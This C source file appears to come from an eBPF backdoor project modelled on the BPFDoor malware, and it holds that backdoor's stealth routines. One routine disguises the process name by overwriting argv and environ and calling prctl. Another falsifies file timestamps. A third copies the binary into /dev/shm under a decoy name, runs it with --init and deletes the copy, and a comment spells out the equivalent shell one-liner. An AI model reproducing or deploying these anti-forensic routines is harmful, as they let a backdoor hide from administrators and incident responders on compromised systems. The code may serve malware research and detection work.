#include "ebpfdoor.h"
#include "stealth.h"

#include <stdio.h>
#include <string.h>
#include <sys/prctl.h>
#include <stdlib.h>
#include <sys/time.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>

int set_process_name(int argc, char** argv, char* new_name) {
    size_t env_size = 0;
    char* argv0 = argv[0];

    for (int i=0; environ[i]; i++) {
        env_size += strlen(environ[i]) + 1;
    }

    char* new_env = malloc(env_size);
    if (new_env == NULL) {
        return -1;
    }

    for (int i = 0; environ[i]; i++) {
        memcpy(new_env, environ[i], strlen(environ[i]) + 1);
        environ[i] = new_env;
        new_env += strlen(environ[i]) + 1;
    }

    char* end = argv[0];

    for (int i = 0; i < argc; i++) {
        end += strlen(argv[i]) + 1;
    }
    for (int i = 0; environ[i]; i++) {
        end += strlen(environ[i]) + 1;
    }

    memset(argv0, 0x00, end - argv0);
    strncpy(argv0, new_name, end - argv0);

    prctl(PR_SET_NAME, (unsigned long)new_name);    
    return 0;
}

int set_custom_time(char* file, time_t new_atime, time_t new_mtime) {
    struct timeval tv[2];

    tv[0].tv_sec = new_atime;
    tv[0].tv_usec = 0;

    tv[1].tv_sec = new_mtime;
    tv[1].tv_usec = 0;

    if (utimes(file, tv) < 0) {
        return -1;
    }

    return 0;
}

int exec_on_temp(char* name, char* temp) {
    /*
    * /bin/rm -f /dev/shm/%s;/bin/cp %s /dev/shm/%s && /bin/chmod 755 /dev/shm/%s && /dev/shm/%s --init && /bin/rm -f /dev/shm/%s
    *
    * Expanded:
    *   /bin/rm -f /dev/shm/kdmtmpflush         ;
    *   /bin/cp bpfdoor /dev/shm/kdmtmpflush    &&
    *   /bin/chmod 755 /dev/shm/kdmtmpflush     &&
    *   /dev/shm/kdmtmpflush --init             &&
    *   /bin/rm -f /dev/shm/kdmtmpflush
    * 
    */

    char target[256];
    snprintf(target, sizeof(target), "/dev/shm/%s", temp);

    // /bin/rm -f /dev/shm/%s; (continue regardless of the result)
    if (access(target, F_OK) == 0) {
        unlink(target);
    }
    
    // /bin/cp bpfdoor /dev/shm/kdmtmpflush && (continue if success)
    char copy_operation[256];
    int copy_len = snprintf(copy_operation, sizeof(copy_operation), "/bin/cp %s %s", name, target);
    if (copy_len < 0 || (size_t)copy_len >= sizeof(copy_operation)) {
        return -1;
    }
    system(copy_operation);

    // /bin/chmod 755 /dev/shm/kdmtmpflush && (continue if success)
    mode_t mode = S_IRWXU | S_IRGRP | S_IXGRP | S_IROTH | S_IXOTH;
    int fd = open(target, O_RDONLY);
    if (access(target, F_OK) == 0) {
        if (fchmod(fd, mode) == -1) {
            close(fd);
            return -1;
        }
    }

    // /dev/shm/kdmtmpflush --init && (continue if success)
    char init_command[256];
    int cmd_len = snprintf(init_command, sizeof(init_command), "%s --init", target);
    if (cmd_len < 0 || (size_t)cmd_len >= sizeof(init_command)) {
        return -1;
    }
    if (system(init_command) == -1) {
        return -1;
    }

    // /bin/rm -f /dev/shm/kdmtmpflush
    unlink(target);

    sleep(2);

    if (access(PID_PATH, F_OK) == 0) {
        return 0;
    }

    return 1;
}